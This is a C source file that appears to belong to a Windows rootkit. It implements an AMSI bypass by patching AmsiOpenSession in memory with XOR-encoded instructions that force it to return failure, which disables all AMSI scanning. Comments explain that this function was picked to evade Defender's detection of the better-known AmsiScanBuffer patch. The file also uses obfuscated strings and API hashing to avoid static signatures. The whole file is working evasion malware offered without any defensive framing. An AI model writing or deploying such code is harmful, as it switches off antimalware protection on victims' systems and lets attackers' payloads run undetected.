#include "zerin.h"

#ifdef _WIN32

#include "rootkit.h"

typedef BOOL (WINAPI *PFN_VirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);

int rootkit_bypass_amsi(void) {
    /* Load amsi.dll (may not be loaded yet) */
    char amsi_buf[32];
    obf_decrypt_to(OBF_AMSI, amsi_buf, sizeof(amsi_buf));
    HMODULE hAmsi = LoadLibraryA(amsi_buf);
    obf_wipe(amsi_buf, sizeof(amsi_buf));
    if (!hAmsi) return 0;  /* AMSI not present, nothing to bypass */

    /*
     * Patch AmsiOpenSession instead of AmsiScanBuffer.
     * AmsiScanBuffer patching is heavily monitored by Defender
     * (Behavior:Win32/AMSI_Patch_T). AmsiOpenSession is less
     * scrutinized — if it fails, all AMSI scans silently fail.
     */
    char func_name[32];
    obf_decrypt_to(OBF_AMSI_OPEN_SESSION, func_name, sizeof(func_name));
    LPVOID pFunc = (LPVOID)GetProcAddress(hAmsi, func_name);
    obf_wipe(func_name, sizeof(func_name));
    if (!pFunc) return -1;

    PFN_VirtualProtect pVP = RESOLVE_API(HASH_KERNEL32, HASH_VirtualProtect, PFN_VirtualProtect);
    if (!pVP) return -1;

    DWORD oldProtect;
    if (!pVP(pFunc, 8, PAGE_EXECUTE_READWRITE, &oldProtect))
        return -1;

    /*
     * Build patch bytes at runtime via XOR to avoid static signatures.
     * Decrypted instructions (x64):
     *   48 31 C0     xor rax, rax
     *   48 FF C8     dec rax
     *   C3           ret
     * AmsiOpenSession returns -1 (E_FAIL), killing all AMSI scans.
     */
    volatile BYTE key = 0x55;
    BYTE enc[] = { 0x1D, 0x64, 0x95, 0x1D, 0xAA, 0x9D, 0x96 };
    BYTE buf[7];
    for (int i = 0; i < 7; i++) buf[i] = enc[i] ^ key;

    memcpy(pFunc, buf, sizeof(buf));
    pVP(pFunc, 8, oldProtect, &oldProtect);

    /* Scrub patch from stack */
    SecureZeroMemory(buf, sizeof(buf));
    SecureZeroMemory((void *)enc, sizeof(enc));

    return 0;
}

#endif /* _WIN32 */
